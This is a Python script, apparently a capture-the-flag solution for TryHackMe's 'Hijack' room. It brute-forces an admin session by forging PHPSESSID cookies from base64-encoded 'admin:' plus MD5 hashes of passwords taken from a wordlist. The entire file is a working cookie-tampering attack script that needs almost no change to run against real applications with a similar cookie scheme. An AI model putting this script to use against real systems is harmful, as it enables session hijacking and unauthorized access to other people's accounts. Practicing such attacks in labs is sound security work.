#!/usr/bin/env python3

# Cookie Tampering
# CWE-565: Reliance on Cookies without Validation and Integrity Checking
# This script was developed to perform a brute-force attack on the session
# cookies for the 'Hijack' challenge on the TryHackMe Platform
# I'm not responsible for any misuse of this script

import requests
import re
import hashlib
import base64 as b64
import urllib.parse
import sys
import time


TARGET      = 'http://hijack.thm/'
LOGIN_URL   = 'http://hijack.thm/login.php'
ADMIN_URL   = 'http://hijack.thm/administration.php'
COOKIE_NAME = 'PHPSESSID'
USER_TARGET = 'admin'
DENIED_MSG  = 'Access denied, only the admin can access this page.'

passwd_lst = list()

with open('passwords_list.txt', 'r', encoding='utf-8') as f:
    for pwd in f.readlines():
        if not pwd:
            continue
        passwd_lst.append(pwd.strip())


session = requests.Session()

headers = {
    "Content-Type": "application/x-www-form-urlencoded",
    "User-Agent": "Mozilla/5.0 (X11; linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36",
    "Origin": "http://hijack.thm",
    "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/jxl,image/avif,image/webp,image/apng,*/*;q=0.8",
    "Referer": "http://hijack.thm/login.php",
    "Accept-Encoding": "gzip, deflate, br",
    "Accept-Language": "es-419,es;q=0.7",
}

session.post(
    LOGIN_URL,
    data={
        "username": "test",
        "password": "testing"
    },
    headers=headers
)

for pwd in passwd_lst:
    md5_hash = hashlib.md5(pwd.encode()).hexdigest()
    raw_cookie = f'{USER_TARGET}:{md5_hash}'
    b64_cookie = b64.b64encode(raw_cookie.encode()).decode()
    cookie_value = urllib.parse.quote(b64_cookie)

    session.cookies.set(COOKIE_NAME, cookie_value, domain="hijack.thm", path="/")
    try:
        res = session.get(ADMIN_URL)

        if DENIED_MSG not in res.text:
            print(f"\n[+] Password found: {pwd}")
            print(f"[i] Cookie value: {cookie_value}")
            break

    except KeyboardInterrupt:
        print(f"\nBYE! ({pwd} - {md5_hash} - {cookie_value})")
        sys.exit()

